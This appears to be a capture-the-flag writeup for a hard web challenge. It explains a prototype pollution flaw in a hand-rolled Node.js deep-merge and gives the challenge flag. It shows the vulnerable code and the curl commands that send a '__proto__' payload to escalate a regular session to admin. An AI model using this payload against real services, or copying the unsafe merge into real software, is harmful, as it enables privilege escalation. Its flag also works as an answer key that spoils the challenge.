# Kanzu Workspace: Writeup (Web, Hard)

**Flag:** `flag{pr0t0typ3_p0llut10n_m4k3s_3v3ry0n3_4dm1n}`
**Bug class:** Prototype pollution (Node.js, CWE-1321) → privilege escalation
**Skills:** recognising a vulnerable deep-merge, crafting a `__proto__` payload, chaining it to an authz check

## Recon

A team workspace app. As a regular member you can save UI preferences; the
"Admin console" at `/admin` is said to be admin-only and holds the master key.
Saving preferences does:

```
PATCH /api/preferences   {"theme":"dark","density":"compact"}
```

The server deep-merges that JSON into your stored settings.

## The vulnerability

The merge is a typical hand-rolled recursive deep-merge:

```js
function deepMerge(target, source) {
  for (const key of Object.keys(source)) {
    if (isObject(source[key])) {
      if (!isObject(target[key])) target[key] = {};
      deepMerge(target[key], source[key]);   // <-- recurses through __proto__
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

`JSON.parse` keeps a `__proto__` key as an own property, so when the source has
`{"__proto__": {...}}`, `deepMerge` recurses into `target["__proto__"]` — which
is `Object.prototype` — and writes onto it. Every object in the process then
inherits whatever you set.

The admin gate reads an inherited property from an object created from the
session's base:

```js
app.get("/admin", (req, res) => {
  const gate = Object.create(s.base);   // inherits this session's base
  if (gate.isAdmin === true) return res.send(adminPage(FLAG));
  res.status(403)...
});
```

## Exploitation

```bash
# 1. get a session cookie
curl -s -c jar http://HOST:PORT/ -o /dev/null
# 2. pollute Object.prototype through the preference merge
curl -s -b jar -X PATCH http://HOST:PORT/api/preferences \
     -H 'Content-Type: application/json' -d '{"__proto__":{"isAdmin":true}}'
# 3. now {}.isAdmin === true, so the admin gate opens
curl -s -b jar http://HOST:PORT/admin        # contains the flag
```

Reference solver: `python3 solve.py http://HOST:PORT`
